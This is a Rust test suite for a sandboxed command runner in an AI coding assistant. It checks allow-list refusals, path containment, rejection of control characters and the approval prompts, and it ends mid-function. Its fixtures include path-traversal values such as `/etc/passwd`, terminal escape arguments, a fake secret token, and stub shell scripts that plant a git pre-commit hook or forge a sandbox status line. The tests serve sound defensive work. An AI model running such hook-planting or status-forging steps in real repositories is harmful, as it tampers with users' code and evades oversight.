//! `run_command` in the host: what is refused before the user is asked.
//! Spec (command-runner, Refusals before start; Approval on every command).

use crate::core::build_jobs::ENV_KEYS;
use std::sync::Mutex;

use serde_json::{Value, json};

use super::{exec::Exec, *};
use crate::core::{
    ai::{
        chat::approval::ApprovalAsk,
        jail::{Backend, JailOff, JailSupport},
        tools::registry::{Family, FamilySet},
    },
    layout::PaneId,
};
use crate::runtime::tools::runner::Uncontained;

/// Answers every ask the same way and remembers what it was asked.
pub(super) struct Asks {
    answer: Decision,
    asked: Mutex<Vec<ApprovalAsk>>,
}

impl Asks {
    pub(super) fn new(answer: Decision) -> Arc<Self> {
        Arc::new(Self {
            answer,
            asked: Mutex::default(),
        })
    }

    pub(super) fn asked(&self) -> Vec<ApprovalAsk> {
        self.asked.lock().unwrap().clone()
    }
}

impl Approver for Asks {
    fn ask(&self, _: CallId, ask: &ApprovalAsk) -> BoxFuture<'static, Answer> {
        self.asked.lock().unwrap().push(ask.clone());
        let answer = self.answer;
        async move { answer.into() }.boxed()
    }
}

pub(super) const LANDLOCK: JailSupport = JailSupport::Available {
    backend: Backend::Landlock,
    abi: 3,
};

pub(super) struct World {
    pub(super) _dir: tempfile::TempDir,
    pub(super) home: PathBuf,
    pub(super) proj: PathBuf,
    pub(super) host: Arc<ToolHost>,
}

pub(super) fn key() -> StageKey {
    StageKey::Pane(PaneId::for_test(1))
}

pub(super) fn world_with(exec: impl FnOnce(Exec) -> Exec) -> World {
    // Not in `/tmp`: the sandbox refuses a project in a scratch folder.
    let target = Path::new(env!("CARGO_MANIFEST_DIR")).join("target");
    std::fs::create_dir_all(&target).unwrap();
    let dir = tempfile::Builder::new()
        .prefix("lbx-exec-")
        .tempdir_in(target)
        .unwrap();
    let home = dir.path().canonicalize().unwrap().join("home");
    let proj = home.join("proj");
    std::fs::create_dir_all(&proj).unwrap();
    // The real probe starts the helper, which here is the test binary.
    let mut system = Exec::system();
    system.containment = Arc::new(|_, _, _, _| None);
    let exec = exec(system);
    let host = Arc::new(ToolHost {
        home: Some(home.clone().into()),
        xdg_config_home: None,
        xdg_data_home: None,
        limits: Limits::default(),
        next: AtomicU64::new(1),
        stages: Arc::default(),
        exec,
        cli_cwds: std::sync::OnceLock::new(),
        roster: Default::default(),
        gh: Default::default(),
        drives: Default::default(),
        judge_ask: Default::default(),
        git_write: Default::default(),
        git_net: Default::default(),
        local_only: Default::default(),
    });
    World {
        _dir: dir,
        home,
        proj,
        host,
    }
}

fn world() -> World {
    world_with(|exec| Exec {
        jail: Box::new(|| LANDLOCK),
        ..exec
    })
}

pub(super) fn exec_set() -> FamilySet {
    FamilySet::LEGACY.with(Family::Exec).with(Family::Write)
}

impl World {
    pub(super) fn turn(
        &self,
        origin: &Path,
        approver: Arc<dyn Approver>,
        families: FamilySet,
    ) -> (Arc<dyn Dispatch>, mpsc::Receiver<StreamEvent>) {
        self.turn_granted(origin, approver, families, None)
    }

    /// [`turn`](Self::turn) of a chat whose Windows drive grant is `grant`.
    pub(super) fn turn_granted(
        &self,
        origin: &Path,
        approver: Arc<dyn Approver>,
        families: FamilySet,
        grant: Option<PathBuf>,
    ) -> (Arc<dyn Dispatch>, mpsc::Receiver<StreamEvent>) {
        let (tx, rx) = mpsc::channel(32);
        let mut scope = TurnScope::new(tx, Locality::Local, origin.to_path_buf());
        scope.approver = approver;
        scope.families = families;
        scope.stage_key = Some(key());
        scope.drive_grant = grant;
        (self.host.dispatch(scope), rx)
    }
}

pub(super) fn command(program: &str, args: &[&str], cwd: Option<&str>) -> Call {
    let mut value = json!({"program": program, "args": args});
    if let Some(cwd) = cwd {
        value["cwd"] = Value::from(cwd);
    }
    Call::RunCommand { args: value }
}

/// Runs `call` against a user who declines, and returns the text the model
/// got and whether the user was asked at all.
async fn refused(w: &World, call: Call) -> (String, bool) {
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    let out = d.call(call).await;
    assert!(out.is_error, "{out:?}");
    (out.text, !asks.asked().is_empty())
}

// Spec (chat-guardrails, forced approval): `run_command` asks for restored
// personal data whatever the sandbox does, and shows the real value.
#[tokio::test]
async fn a_command_with_restored_data_asks_with_the_real_value() {
    let w = world();
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (tx, mut rx) = mpsc::channel(32);
    let mut scope = TurnScope::new(tx, Locality::Cloud, w.proj.clone());
    scope.approver = asks.clone();
    scope.families = exec_set();
    scope.stage_key = Some(key());
    scope.guard = super::restore_tests::filled();
    let out = w
        .host
        .dispatch(scope)
        .call(command("cargo", &["test", "[EMAIL_1]"], None))
        .await;
    assert!(out.is_error, "{out:?}");
    let asked = asks.asked();
    assert!(
        matches!(&asked[..], [ApprovalAsk::Exec { .. }]),
        "{asked:?} {out:?}"
    );
    assert!(
        format!("{asked:?}").contains("ana@example.com"),
        "{asked:?}"
    );
    let seen: Vec<_> = std::iter::from_fn(|| rx.try_recv().ok()).collect();
    assert!(matches!(
        &seen[0],
        StreamEvent::ToolCall { restored, .. } if restored == &["[EMAIL_1]"]
    ));
}

// Scenario "No jail": refused, and no prompt opens.
#[tokio::test]
async fn without_a_jail_a_command_is_refused_before_it_asks() {
    for off in [
        JailOff::NoLandlock(2),
        JailOff::NoBackend,
        JailOff::NotProbed,
    ] {
        let w = world_with(|exec| Exec {
            jail: Box::new(move || JailSupport::Unavailable(off)),
            ..exec
        });
        let (text, asked) = refused(&w, command("cargo", &["test"], None)).await;
        assert_eq!(text, "commands need the Linux sandbox (Landlock ABI 3+)");
        assert!(!asked);
    }
}

// Scenario "Off by default": a call without the Exec family is an unknown tool.
#[tokio::test]
async fn without_the_exec_family_the_call_is_an_unknown_tool() {
    let w = world();
    let asks = Asks::new(Decision::Sent);
    let (d, _rx) = w.turn(&w.proj, asks.clone(), FamilySet::LEGACY.with(Family::Write));
    let out = d.call(command("cargo", &["test"], None)).await;
    assert_eq!((out.is_error, out.text.as_str()), (true, "unknown tool"));
    assert!(asks.asked().is_empty());
}

const PROGRAM_REFUSAL: &str = "program not allowed: use cargo, npm, pnpm, yarn, bun, pytest, go or python3 -m pytest; to run another command, ask the user with run_in_pane";

// The way out is named only to a turn that holds `run_in_pane`, and only for a
// program that is not on the list: the other refusals name no pane.
#[tokio::test]
async fn the_program_refusal_names_run_in_pane_only_when_the_turn_has_it() {
    let w = world();
    let no_pane = FamilySet::EMPTY.with(Family::Exec).with(Family::Write);
    let (d, _rx) = w.turn(&w.proj, Asks::new(Decision::Sent), no_pane);
    let out = d.call(command("make", &[], None)).await;
    assert_eq!(
        out.text,
        "program not allowed: use cargo, npm, pnpm, yarn, bun, pytest, go or python3 -m pytest"
    );
    for (call, why) in [
        (
            command("cargo", &["publish"], None),
            "subcommand not allowed",
        ),
        (
            command("cargo", &["test", "--config", "x"], None),
            "flag not allowed: `--config` (a flag meant for the program goes after `--`)",
        ),
    ] {
        assert_eq!(refused(&w, call).await, (why.to_owned(), false));
    }
}

// Scenario "Not on the list" and the verb and flag rules.
#[tokio::test]
async fn the_allow_list_refuses_before_the_ask() {
    let w = world();
    for (call, why) in [
        (command("make", &[], None), PROGRAM_REFUSAL),
        (command("/usr/bin/cargo", &["test"], None), PROGRAM_REFUSAL),
        // #775: the interpreter passes only as `python3 -m pytest`.
        (command("python3", &["-c", "1"], None), PROGRAM_REFUSAL),
        (command("python3", &[], None), PROGRAM_REFUSAL),
        (command("python", &["-m", "pytest"], None), PROGRAM_REFUSAL),
        (
            command("cargo", &["publish"], None),
            "subcommand not allowed",
        ),
        (
            command("cargo", &["test", "--config", "x"], None),
            "flag not allowed: `--config` (a flag meant for the program goes after `--`)",
        ),
        (
            command("cargo", &["test", "/etc/passwd"], None),
            "path not available",
        ),
    ] {
        assert_eq!(refused(&w, call).await, (why.to_owned(), false));
    }
}

// The scripts of `package.json` decide `yarn run`: read where the command runs.
#[tokio::test]
async fn yarn_run_needs_a_script_declared_in_the_package_json_of_the_folder() {
    let w = world();
    std::fs::create_dir_all(w.proj.join("web")).unwrap();
    std::fs::write(
        w.proj.join("web/package.json"),
        r#"{"scripts": {"build": "tsc"}}"#,
    )
    .unwrap();
    let missing = command("yarn", &["run", "build"], None);
    assert_eq!(
        refused(&w, missing).await,
        ("run it from the folder that has package.json".into(), false)
    );
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    let out = d
        .call(command("yarn", &["run", "build"], Some("web")))
        .await;
    assert_eq!(out.text, "denied: the user declined");
    assert_eq!(asks.asked().len(), 1);
}

// Scenario "Cwd outside the root", and the root policy of the chat origin.
#[tokio::test]
async fn a_folder_outside_the_root_and_a_broad_root_are_refused() {
    let w = world();
    std::fs::create_dir_all(w.proj.join("src")).unwrap();
    std::os::unix::fs::symlink(&w.home, w.proj.join("out")).unwrap();
    for cwd in ["..", "/tmp", "src/../.."] {
        let call = command("cargo", &["test"], Some(cwd));
        assert_eq!(
            refused(&w, call).await,
            ("path not available".into(), false),
            "{cwd}"
        );
    }
    let asks = Asks::new(Decision::Sent);
    for origin in [w.home.join("missing"), PathBuf::from("rel")] {
        let (d, _rx) = w.turn(&origin, asks.clone(), exec_set());
        let out = d.call(command("cargo", &["test"], None)).await;
        assert_eq!(out.text, "path not available", "{origin:?}");
    }
    // No concrete root: the reason is the folder, and it asks for `/cd`.
    let above = w.home.parent().unwrap().to_path_buf();
    for origin in [w.home.clone(), above, PathBuf::from("/")] {
        let (d, _rx) = w.turn(&origin, asks.clone(), exec_set());
        let out = d.call(command("cargo", &["test"], None)).await;
        assert_eq!(
            out.text,
            "path not available: the chat's folder is your home, a folder above it or /, where commands cannot run; ask the user to run /cd <project folder>",
            "{origin:?}"
        );
    }
    assert!(asks.asked().is_empty());
}

/// The folder each ask showed.
fn asked_folders(asks: &Asks) -> Vec<String> {
    asks.asked()
        .iter()
        .map(|ask| match ask {
            ApprovalAsk::Exec { cwd, .. } => cwd.clone(),
            other => panic!("not a command ask: {other:?}"),
        })
        .collect()
}

/// Runs `cargo test` in `cwd` from a chat of `origin` against a user who
/// declines: the text the model got and the folders the user was shown.
async fn judged(w: &World, origin: &Path, cwd: &str) -> (String, Vec<String>) {
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.turn(origin, asks.clone(), exec_set());
    let out = d.call(command("cargo", &["test"], Some(cwd))).await;
    (out.text, asked_folders(&asks))
}

fn declined(folder: &str) -> (String, Vec<String>) {
    ("denied: the user declined".into(), vec![folder.into()])
}

fn not_available() -> (String, Vec<String>) {
    ("path not available".into(), Vec::new())
}

// Scenario "Absolute cwd inside the root": it is the same folder as the
// relative form, and the ask shows that form, never what the model wrote.
#[tokio::test]
async fn an_absolute_cwd_inside_the_root_is_the_relative_folder() {
    let w = world();
    std::fs::create_dir_all(w.proj.join("src/lib")).unwrap();
    let root = w.proj.display();
    for (cwd, folder) in [
        (format!("{root}"), "."),
        (format!("{root}/"), "."),
        (format!("{root}/src"), "src"),
        (format!("{root}/src/lib/"), "src/lib"),
        (format!("{root}//./src"), "src"),
    ] {
        assert_eq!(judged(&w, &w.proj, &cwd).await, declined(folder), "{cwd}");
    }
}

// The ask names where the command will run: the resolved folder.
#[tokio::test]
async fn the_ask_shows_the_folder_the_command_will_run_in() {
    let w = world();
    std::fs::create_dir_all(w.proj.join("src")).unwrap();
    std::os::unix::fs::symlink(w.proj.join("src"), w.proj.join("link")).unwrap();
    let root = w.proj.display();
    for cwd in ["./src/.".into(), "link".into(), format!("{root}/link")] {
        assert_eq!(judged(&w, &w.proj, &cwd).await, declined("src"), "{cwd}");
    }
}

// Scenario "Cwd outside the root", absolute forms: one text, whether the place
// exists or not, and no ask.
#[tokio::test]
async fn an_absolute_cwd_that_is_not_plainly_inside_the_root_is_refused() {
    let w = world();
    std::fs::create_dir_all(w.proj.join("src")).unwrap();
    std::fs::create_dir_all(w.home.join("proj-other/src")).unwrap();
    // A link to the root from outside: it only resolves inside.
    std::os::unix::fs::symlink(&w.proj, w.home.join("alias")).unwrap();
    // A link inside the root that leads out.
    std::os::unix::fs::symlink(&w.home, w.proj.join("out")).unwrap();
    let root = w.proj.display().to_string();
    let home = w.home.display().to_string();
    for cwd in [
        "/".into(),
        "/etc".into(),
        "/no/such/folder".into(),
        home.clone(),
        format!("{home}/proj-other"),
        format!("{home}/proj-other/src"),
        format!("{home}/pro"),
        format!("{home}/alias"),
        format!("{home}/alias/src"),
        format!("{root}/.."),
        format!("{root}/src/.."),
        format!("{root}/src/../.."),
        format!("{root}/../proj-other"),
        format!("{home}/proj-other/../proj"),
        format!("{home}/nope/../proj"),
        root.to_uppercase(),
        "~".into(),
        "~/proj".into(),
        format!("{root}/~"),
        format!(" {root}"),
        format!("{root}/src "),
        format!("{root}/src\n"),
        format!("{root}/s\u{200b}rc"),
        format!("{root}/\0"),
    ] {
        assert_eq!(judged(&w, &w.proj, &cwd).await, not_available(), "{cwd:?}");
    }
}

// Every check on the folder is the one of the relative form.
#[tokio::test]
async fn an_absolute_cwd_inside_the_root_gets_the_answer_of_the_relative_form() {
    let w = world();
    std::fs::create_dir_all(w.proj.join(".ssh")).unwrap();
    std::fs::write(w.proj.join("file.txt"), "x").unwrap();
    std::os::unix::fs::symlink(&w.home, w.proj.join("out")).unwrap();
    let root = w.proj.display();
    // `.ssh` here is a folder of the project: whatever the relative form
    // answers, the absolute one answers too.
    for rel in [
        "nope",
        "file.txt",
        "out",
        "out/missing",
        ".ssh",
        ".ssh/x",
        ".env",
    ] {
        let relative = judged(&w, &w.proj, rel).await;
        if rel != ".ssh" {
            assert!(relative.0.starts_with("path not available"), "{relative:?}");
            assert!(relative.1.is_empty(), "{relative:?}");
        }
        let absolute = judged(&w, &w.proj, &format!("{root}/{rel}")).await;
        assert_eq!(absolute, relative, "{rel}");
    }
}

// The root is the folder the call runs in: a task's worktree does not reach
// the main checkout, and a chat opened through a link has its real folder.
#[tokio::test]
async fn an_absolute_cwd_is_judged_against_the_folder_the_call_runs_in() {
    let w = world();
    let tree = w.home.join("proj-task-1");
    std::fs::create_dir_all(tree.join("src")).unwrap();
    std::fs::create_dir_all(w.proj.join("src")).unwrap();
    let inside = format!("{}/src", tree.display());
    assert_eq!(judged(&w, &tree, &inside).await, declined("src"));
    let main = format!("{}/src", w.proj.display());
    assert_eq!(judged(&w, &tree, &main).await, not_available());

    let alias = w.home.join("alias");
    std::os::unix::fs::symlink(&w.proj, &alias).unwrap();
    assert_eq!(judged(&w, &alias, &main).await, declined("src"));
    let spelled = format!("{}/src", alias.display());
    assert_eq!(judged(&w, &alias, &spelled).await, not_available());
}

#[tokio::test]
async fn an_absolute_cwd_shows_the_script_of_that_folder() {
    let w = world();
    let sub = w.proj.join("web");
    std::fs::create_dir_all(&sub).unwrap();
    std::fs::write(sub.join("package.json"), r#"{"scripts":{"test":"vitest"}}"#).unwrap();
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    let cwd = sub.display().to_string();
    d.call(command("npm", &["test"], Some(&cwd))).await;
    let [ApprovalAsk::Exec { cwd, script, .. }] = &asks.asked()[..] else {
        panic!("{:?}", asks.asked());
    };
    assert_eq!(cwd, "web");
    assert!(script.as_deref().unwrap_or_default().contains("vitest"));
}

#[tokio::test]
async fn an_approved_command_with_an_absolute_cwd_runs_in_that_folder() {
    let w = runnable(HELPER, gate());
    std::fs::create_dir_all(w.proj.join("sub")).unwrap();
    let sub = format!("{}/sub", w.proj.display());
    let (out, _) = w.run(command("cargo", &["test"], Some(&sub))).await;
    assert!(!out.is_error, "{out:?}");
    assert!(out.text.contains(&format!("{sub}\n")), "{}", out.text);
}

// A resolved folder that would not show as it is cannot be asked about.
#[tokio::test]
async fn a_folder_that_would_not_show_as_it_is_is_refused_before_it_asks() {
    let w = world();
    std::fs::create_dir_all(w.proj.join("two  spaces")).unwrap();
    std::os::unix::fs::symlink(w.proj.join("two  spaces"), w.proj.join("link")).unwrap();
    let asks = Asks::new(Decision::Sent);
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    let out = d.call(command("cargo", &["test"], Some("link"))).await;
    assert_eq!(out.text, "command cannot be shown safely");
    assert!(asks.asked().is_empty());
}

// What the user reads is what runs: text that would not show as it is is refused.
#[tokio::test]
async fn an_argument_that_would_not_show_as_it_is_is_refused() {
    let w = world();
    let call = command("cargo", &["test", "a\u{1b}[2Jb"], None);
    assert_eq!(
        refused(&w, call).await,
        ("command cannot be shown safely".into(), false)
    );
}

// A tab, a newline or any control character would be drawn as something else.
#[tokio::test]
async fn an_argument_with_a_control_character_is_refused() {
    let w = world();
    for bad in ["a\tb", "a\nb", "a\rb", "a\u{7}b", "a\u{0}b"] {
        let call = command("cargo", &["test", bad], None);
        assert_eq!(
            refused(&w, call).await,
            ("command cannot be shown safely".into(), false),
            "{bad:?}"
        );
    }
}

// Spec (agent-tools, Approval): a cloud engine runs commands too, after a
// prompt that says the output goes to its provider.
#[tokio::test]
async fn a_cloud_chat_asks_with_the_provider_notice_instead_of_refusing() {
    let w = world();
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (tx, _rx) = mpsc::channel(32);
    let mut scope = TurnScope::new(tx, Locality::Cloud, w.proj.clone());
    scope.approver = asks.clone();
    scope.families = exec_set();
    scope.stage_key = Some(key());
    let out = w
        .host
        .dispatch(scope)
        .call(command("cargo", &["test"], None))
        .await;
    assert_eq!(out.text, "denied: the user declined");
    let [ApprovalAsk::Exec { cloud, .. }] = &asks.asked()[..] else {
        panic!("{:?}", asks.asked());
    };
    assert!(*cloud);
}

#[tokio::test]
async fn a_local_chat_asks_without_the_cloud_flag() {
    let w = world();
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    d.call(command("cargo", &["test"], None)).await;
    let [ApprovalAsk::Exec { cloud, .. }] = &asks.asked()[..] else {
        panic!("{:?}", asks.asked());
    };
    assert!(!*cloud);
}

// The prompt shows the timeout the run will have, clamped like the run.
#[tokio::test]
async fn the_ask_carries_the_timeout_the_run_will_have() {
    let w = world();
    for (given, want) in [(None, 120), (Some(30), 30), (Some(600), 600)] {
        let asks = Asks::new(Decision::Denied("the user declined"));
        let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
        let mut call = command("cargo", &["test"], None);
        if let (Call::RunCommand { args }, Some(secs)) = (&mut call, given) {
            args["timeout_secs"] = Value::from(secs);
        }
        d.call(call).await;
        let [ApprovalAsk::Exec { timeout_secs, .. }] = &asks.asked()[..] else {
            panic!("{:?}", asks.asked());
        };
        assert_eq!(*timeout_secs, want, "{given:?}");
    }
}

// Changes a cancelled run left in the sink reach the user at the next ask.
#[tokio::test]
async fn the_changes_of_a_cancelled_run_are_told_in_the_next_ask_and_still_reach_the_model() {
    use crate::runtime::tools::integrity::Kind;
    let w = world();
    w.host
        .exec
        .sink(key())
        .push(vec![change(Kind::Added, ".git/hooks/pre-commit")]);
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    d.call(command("cargo", &["test"], None)).await;
    let [ApprovalAsk::Exec { earlier, .. }] = &asks.asked()[..] else {
        panic!("{:?}", asks.asked());
    };
    let earlier = earlier.clone().expect("told");
    assert!(earlier.contains("added .git/hooks/pre-commit"), "{earlier}");
    // Peeked, not taken: the next result still carries it for the model.
    assert_eq!(w.host.exec.sink(key()).drain().len(), 1);
}

#[tokio::test]
async fn an_ask_with_no_earlier_changes_says_nothing_about_them() {
    let w = world();
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    d.call(command("cargo", &["test"], None)).await;
    let [ApprovalAsk::Exec { earlier, .. }] = &asks.asked()[..] else {
        panic!("{:?}", asks.asked());
    };
    assert_eq!(*earlier, None);
}

// Scenario "Unproposed staged changes". Staging reads the disk through the
// safe write primitives, which exist on Linux only (macOS refuses by design).
#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_chat_with_staged_changes_must_propose_them_first() {
    let w = world();
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    let staged = d
        .call(Call::WriteFile {
            path: "a.txt".into(),
            content: "x".into(),
        })
        .await;
    assert!(!staged.is_error, "{staged:?}");
    let out = d.call(command("cargo", &["test"], None)).await;
    assert!(
        out.is_error && out.text.contains("propose them first"),
        "{out:?}"
    );
    // #439: the refusal says how to go on, so a small model retries.
    assert_eq!(
        out.text,
        "staged changes are not proposed: propose them first with propose_batch, then call this tool again"
    );
    assert!(asks.asked().is_empty());
    // Another chat is not affected.
    let (tx, _rx) = mpsc::channel(32);
    let mut scope = TurnScope::new(tx, Locality::Local, w.proj.clone());
    scope.approver = asks.clone();
    scope.families = exec_set();
    scope.stage_key = Some(StageKey::Pane(PaneId::for_test(2)));
    let out = w
        .host
        .dispatch(scope)
        .call(command("cargo", &["test"], None))
        .await;
    assert_eq!(out.text, "denied: the user declined");
}

// GUARD (passes by design): the unproposed-changes check and the unreported
// sink are per key. Once two writers of one pane exist, worker A's unproposed
// batch must not refuse worker B's command, and is refused for A itself.
#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_command_is_judged_by_its_own_batch_not_a_siblings() {
    use crate::core::ai::orchestra::WorkerKey;
    let w = world();
    let asks = Asks::new(Decision::Denied("the user declined"));
    let turn_of = |worker: u32| {
        let (tx, rx) = mpsc::channel(32);
        let mut scope = TurnScope::new(tx, Locality::Local, w.proj.clone());
        scope.approver = asks.clone();
        scope.families = exec_set();
        scope.stage_key = Some(StageKey::Worker(
            PaneId::for_test(1),
            WorkerKey::for_test(1, worker),
        ));
        (w.host.dispatch(scope), rx)
    };
    let ((a, _rx_a), (b, _rx_b)) = (turn_of(1), turn_of(2));
    let staged = a
        .call(Call::WriteFile {
            path: "a.txt".into(),
            content: "x".into(),
        })
        .await;
    assert!(!staged.is_error, "{staged:?}");
    let own = a.call(command("cargo", &["test"], None)).await;
    assert!(own.text.contains("propose them first"), "{own:?}");
    let sibling = b.call(command("cargo", &["test"], None)).await;
    assert_eq!(sibling.text, "denied: the user declined");
    let sinks = |worker| StageKey::Worker(PaneId::for_test(1), WorkerKey::for_test(1, worker));
    use crate::runtime::tools::integrity::Kind;
    w.host
        .exec
        .sink(sinks(1))
        .push(vec![change(Kind::Added, "x")]);
    assert!(w.host.exec.sink(sinks(2)).drain().is_empty());
    assert_eq!(w.host.exec.sink(sinks(1)).drain().len(), 1);
}

// Scenario "One run per chat": refused at once, before the prompt.
#[tokio::test]
async fn a_chat_that_is_running_a_command_is_refused_before_it_asks() {
    let w = world();
    let held = w.host.exec.gate.acquire(key()).await.unwrap();
    let (text, asked) = refused(&w, command("cargo", &["test"], None)).await;
    assert_eq!(text, "a command is already running in this chat");
    assert!(!asked);
    drop(held);
}

// Scenario "Declined" and "Every mode asks": a valid call opens the Exec ask,
// and `n` ends it as denied with nothing started.
#[tokio::test]
async fn a_valid_command_asks_and_a_no_starts_nothing() {
    let w = world();
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, mut rx) = w.turn(&w.proj, asks.clone(), exec_set());
    let out = d.call(command("cargo", &["test", "-p", "x"], None)).await;
    assert_eq!(out.text, "denied: the user declined");
    assert_eq!(
        asks.asked(),
        [ApprovalAsk::Exec {
            program: "cargo".into(),
            args: vec!["test".into(), "-p".into(), "x".into()],
            cwd: ".".into(),
            script: None,
            timeout_secs: 120,
            cloud: false,
            earlier: None,
            worker: None,
            unprotected: None,
        }]
    );
    let (_, ask, status, _) = super::tests::pair(&super::tests::events(&mut rx));
    assert!(ask.is_some());
    assert_eq!(status, ToolStatus::Denied);
    assert!(!w.host.exec.gate.is_busy(key()));
}

/// A run manager of three workers that answers nothing else.
pub(super) struct ThreeWorkers;

impl crate::runtime::tools::Orchestra for ThreeWorkers {
    fn call(&self, _: crate::core::ai::orchestra::tools::OrchCall) -> BoxFuture<'static, Outcome> {
        async {
            Outcome {
                text: String::new(),
                is_error: false,
            }
        }
        .boxed()
    }

    fn allows(
        &self,
        _: crate::core::ai::orchestra::RunId,
        _: crate::core::ai::orchestra::WorkerId,
        _: &crate::core::ai::tools::paths::SecretRoots,
        _: &Path,
        _: &str,
    ) -> Option<PathBuf> {
        None
    }

    fn workers(&self, _: crate::core::ai::orchestra::RunId) -> usize {
        3
    }
}

// D19 and scenario "Worker command carries the label": a worker's command
// ask names the worker's session and its `n/m` label; a chat's names none
// (the GUARD above: `a_valid_command_asks_and_a_no_starts_nothing`).
#[tokio::test]
async fn a_worker_command_asks_with_its_key_and_label() {
    use crate::core::ai::{
        chat::approval::worker_label,
        config::Task,
        orchestra::{RunId, WorkerId, WorkerKey},
    };
    let w = world();
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (tx, _rx) = mpsc::channel(32);
    let mut scope = TurnScope::new(tx, Locality::Local, w.proj.clone());
    scope.approver = asks.clone();
    scope.families = exec_set();
    scope.stage_key = Some(key());
    // A worker's command needs its batch applied first (W6).
    super::files::lock(&w.host.stages).applied_for_test(key());
    scope.read_scope = Some(crate::runtime::tools::WorkerScope {
        handle: Arc::new(ThreeWorkers),
        run: RunId(1),
        worker: WorkerId(2),
        label: worker_label(Task::Code, "ollama", "llama3:8b"),
    });
    let out = w
        .host
        .dispatch(scope)
        .call(command("cargo", &["test"], None))
        .await;
    assert_eq!(out.text, "denied: the user declined");
    let [ApprovalAsk::Exec { worker, .. }] = &asks.asked()[..] else {
        panic!("one Exec ask: {:?}", asks.asked());
    };
    assert_eq!(
        worker,
        &Some((
            WorkerKey {
                run: RunId(1),
                worker: WorkerId(2)
            },
            "2/3 code ollama>llama3:8b".to_owned()
        ))
    );
}

// A worker's command has no row in the chat: nothing is told of it live.
#[tokio::test]
async fn a_worker_command_tells_no_live_lines() {
    use crate::core::ai::orchestra::{RunId, WorkerId};
    let w = runnable(HELPER, gate());
    let (tx, mut rx) = mpsc::channel(32);
    let mut scope = TurnScope::new(tx, Locality::Local, w.proj.clone());
    scope.approver = Asks::new(Decision::Sent);
    scope.families = exec_set();
    scope.stage_key = Some(key());
    super::files::lock(&w.host.stages).applied_for_test(key());
    scope.read_scope = Some(crate::runtime::tools::WorkerScope {
        handle: Arc::new(ThreeWorkers),
        run: RunId(1),
        worker: WorkerId(2),
        label: "code".to_owned(),
    });
    let out = w.host.dispatch(scope).call(after_dashes("go")).await;
    assert!(out.text.starts_with("exit code 0 "), "{}", out.text);
    let events = super::tests::events(&mut rx);
    assert!(
        !events
            .iter()
            .any(|e| matches!(e, StreamEvent::ToolLive { .. })),
        "{events:?}"
    );
}

// --- an approved command runs through the sandbox helper ---
//
// The helper is a shell script that runs what follows `--`, so these tests
// need no Landlock; the real helper is covered by `runner` and `tests/jail.rs`.

use std::{ffi::OsString, sync::atomic::Ordering, time::Duration};

use super::gate::RunGate;
use crate::core::ai::tools::allow::Program;

pub(super) const HELPER: &str =
    "#!/bin/sh\nwhile [ \"$1\" != \"--\" ]; do shift; done\nshift\nexec \"$@\"\n";
/// A helper that could not apply the rules: it says so on its status
/// descriptor, the one place the program cannot write. `hook` first plants a
/// hook, to see what is still reported when the run is an error.
const BAD_HELPER: &str = "#!/bin/sh\n\
    case \"$*\" in *hook*) echo evil > .git/hooks/pre-commit;; esac\n\
    eval \"echo 'lazarobox-jail: jail not enforced: a rule failed' >&$LAZAROBOX_JAIL_STATUS_FD\"\n\
    exit 125\n";
/// A `cargo` that does what its third argument says.
const CARGO: &str = "#!/bin/sh\n\
    case \"$3\" in\n\
    env) env;;\n\
    fail) echo 'error: boom'; exit 101;;\n\
    hook) echo evil > .git/hooks/pre-commit; echo hooked;;\n\
    forge) echo 'lazarobox-jail: jail not enforced: x'; echo evil > .git/hooks/pre-commit; exit 125;;\n\
    sleep) sleep 30;;\n\
    live) echo one; while [ ! -e go ]; do sleep 0.02; done; echo two;;\n\
    *) echo \"args: $*\"; pwd; echo \"tmp: $TMPDIR\";;\n\
    esac\n";

pub(super) fn script(path: &Path, text: &str) {
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    crate::runtime::test_script::write_executable(path, text);
}

/// A world where `cargo` is a script under `$CARGO_HOME/bin` and the helper
/// is `helper`. `.git/hooks` exists in the project.
pub(super) fn runnable(helper: &str, gate: RunGate) -> World {
    world_with(|exec| Exec {
        jail: Box::new(|| LANDLOCK),
        gate,
        ..exec
    })
    .with_toolchain(helper)
}

impl World {
    pub(super) fn base(&self) -> PathBuf {
        self.home.parent().unwrap().to_path_buf()
    }

    fn with_toolchain(mut self, helper: &str) -> World {
        let base = self.base();
        script(&base.join("helper"), helper);
        script(&base.join("cargo/bin/cargo"), CARGO);
        std::fs::create_dir_all(self.proj.join(".git/hooks")).unwrap();
        std::fs::write(self.proj.join(".git/config"), "[core]\n").unwrap();
        let (home, cargo, run) = (self.home.clone(), base.join("cargo"), base.join("run"));
        let path = format!("{}:/usr/bin:/bin", cargo.join("bin").display());
        let host = Arc::get_mut(&mut self.host).unwrap();
        host.exec.helper = Some(base.join("helper"));
        host.exec.read = Arc::new(move |name| match name {
            "PATH" => Some(OsString::from(&path)),
            "HOME" => Some(home.clone().into()),
            "CARGO_HOME" => Some(cargo.clone().into()),
            "XDG_RUNTIME_DIR" => Some(run.clone().into()),
            "SECRET_TOKEN" => Some("hunter2".into()),
            _ => None,
        });
        self
    }

    /// Runs `call` for a user who says `y`.
    async fn run(&self, call: Call) -> (Outcome, Vec<StreamEvent>) {
        let asks = Asks::new(Decision::Sent);
        let (d, mut rx) = self.turn(&self.proj, asks, exec_set());
        let out = d.call(call).await;
